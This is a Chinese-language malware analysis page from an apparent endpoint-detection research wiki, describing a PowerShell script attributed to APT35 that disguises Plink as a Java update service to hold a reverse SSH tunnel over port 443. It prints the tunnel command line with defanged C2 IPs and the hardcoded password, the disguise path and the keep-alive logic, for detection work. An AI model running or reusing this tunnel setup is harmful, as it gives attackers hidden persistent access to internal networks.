---
title: "APT 2026-08 伊朗 CharmingKitten（APT35）iis.ps1（伪装 Java Update Services 的 Plink 443 反向 SSH 隧道与并发 Runspace 实样）"
type: sample-analysis
track: APT攻击
platform: Windows
family: "CharmingKitten-APT35-Tunnel"
sha256: 2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d
first_seen: "2026-08-10"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\2447a57cee38107f\\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] OilRig（APT34）LinkedIn假招聘恶意宏文档与反沙箱DNS隧道后门.md"
attack_surface: ["PowerShell script", "reverse SSH tunnel"]
coercion_mechanisms: ["fake Java Update service", "hidden cmd.exe launch"]
evasion_techniques: ["port-443 SSH blending", "dual-C2 failover"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] OilRig（APT34）LinkedIn假招聘恶意宏文档与反沙箱DNS隧道后门.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# APT 2026-08 伊朗 CharmingKitten（APT35）iis.ps1（伪装 Java Update Services 的 Plink 443 反向 SSH 隧道与并发 Runspace 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` |
| **归档 SHA-256（MalwareBazaar）** | `2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` |
| **原始文件名 / 类型** | `iis.ps1` / `ps1`（`21,076` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `CharmingKitten-APT35-Tunnel` |
| **首次捕获日期 / 情报标签** | `2026-08-10` / `104-236-230-184, charmingKitten, greenspile-com, opendir, ps1, WsgiDAV` |
| **本地解包实样路径** | [2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/2447a57cee38107f/2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\2447a57cee38107f\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1`) |
| **本地原始加密归档路径** | [2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip`) |
| **挂载父页面** | [[[APT] OilRig（APT34）LinkedIn假招聘恶意宏文档与反沙箱DNS隧道后门]] |

## 2. 实样深度逆向摘要

2026-08-10 实时捕获的伊朗国家级威胁组织 **`CharmingKitten / APT35`** 21 KB 隧道持久化脚本 `iis.ps1`。脚本将合法 Plink SSH 工具伪装存放在 **`C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe`**，通过 **`echo Y | $Path <C2> -P 443 -C -R 127[.]0[.]0[.]1:9090:127[.]0[.]0[.]1:49450 -l server -pw <redacted>`** 自动确认主机指纹并在 443 端口建立压缩反向 SSH 隧道（双 C2 容灾 `104[.]236[.]230[.]184` 与 `91[.]224[.]104[.]112`），同时借异步 PowerShell `Runspace`（`WRunner` / `PRunner`）每 60 秒保活守护。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`ps1` / `21,076` 字节
- **提取网络指标（已去活）**：`hxxp://127[.]0[.]0[.]1:49450/`
- 合法 SSH 客户端伪装 + 443 反向隧道铁证：`C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe` 实为改名 Plink，利用 `-P 443 -C -R 127.0.0.1:9090:127.0.0.1:49450` 穿透企业仅放行 HTTPS 的出口防火墙。
- 双 C2 + 并发 Runspace 保活：每 60 秒轮询检测连接并主备切换 `104[.]236[.]230[.]184` / `91[.]224[.]104[.]112`。

## 4. 真实诱导与攻击链还原

凭据钓鱼或边缘漏洞突破内网后部署 `iis.ps1` -> 释放改名 Plink 至 `Microsoft\Diagnostic\` 目录 -> 自动接受指纹建立 443 端口反向 SSH 隧道 -> 持久暴露内网代理端口 `49450` 供攻击者横向移动。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 静态命中 `echo Y | ... -P 443 -C -R` + `ProgramData\Microsoft\Diagnostic\` 伪系统名路径；`HSDR` 拦截伪装为 Java 更新程序却携带 Plink 反向转发命令行参数的异常进程。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 样本为全明文 PowerShell（printable_ratio 1.0），反向 SSH 隧道参数、伪装服务路径与硬编码口令等显式行为串可被静态门控命中；但不存在 UI 密码框/网页登录框/覆盖层，SG 命中来自脚本文本层而非界面诱骗层。
- **落盘二进制精确校验**：`SHA-256 = 2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/2447a57cee38107f/2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1)

**实证复核摘要**：样本为 21,076 字节全明文 PowerShell（printable_ratio 1.0，SHA-256 与 MD 一致，deep_byte_verified），静态可完整核验：滥用 Plink 以 443 端口向两个硬编码 C2 建立反向 SSH 隧道，配合 Runspace 并发与 60 秒守护轮询，执行体经 Microsoft Diagnostic 目录做服务名伪装。样本无任何 UI 密码框、网页登录框或银行覆盖层（has_pwd_input=false、ui_pwd_hits 为空），属静默后台隧道/投递维持阶段而非用户面诱骗，故建议由 APT 诱骗主轨拆分至 rat_loader_dropper 子轨；其攻击链上游诱饵（LinkedIn 假招聘宏文档）不在本文件字节范围内。

**本地磁盘实测证据锚点**：
- text_head 实测：脚本向 104[.]236[.]230[.]184 与 91[.]224[.]104[.]112 发起 `echo Y | $Path $domain -P 443 -C -R 127[.]0[.]0[.]1:9090:127[.]0[.]0[.]1:49450 -l server -pw dark197601`，经伪装为 `C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe` 的 Plink 建立 443 端口反向 SSH 隧道，并以 start-process cmd.exe -WindowStyle Hidden 静默执行
- text_tail 实测：通过 runspacefactory/PowerShell 创建并发 Runspace，AddScript 内 Sleep 10 后重入函数 P，末尾 `while($true){ Start-Sleep 60 }` 构成守护轮询，且 gameplay 为双 C2 域名 DNS 探测失败后自动切换的失效保护逻辑

**自查纠偏记录（较旧版报告修正项）**：
- MD 将归因写为 CharmingKitten/APT35，但 ground_truth 仅可见双 C2 IP、Plink 参数与内嵌口令，族群归因无法由字节独立核验，应视为外部情报而非实测事实
- MD 的 coercion 口径为“伪装 Java 更新服务二进制”，但 ground_truth 显示 has_pwd_input=false、ui_pwd_hits=[]，无任何 UI 密码框或网页诱骗面，伪装仅为文件路径字符串，不含投放/下载逻辑
- ground_truth 的 urls 字段仅提取到回环地址 hxxp://127[.]0[.]0[.]1:49450/，两个硬编码公网 C2 IP 以纯 IP 形式出现在 text_head 而未进入 urls 字段
<!-- CLAUDE_AUDIT_END -->
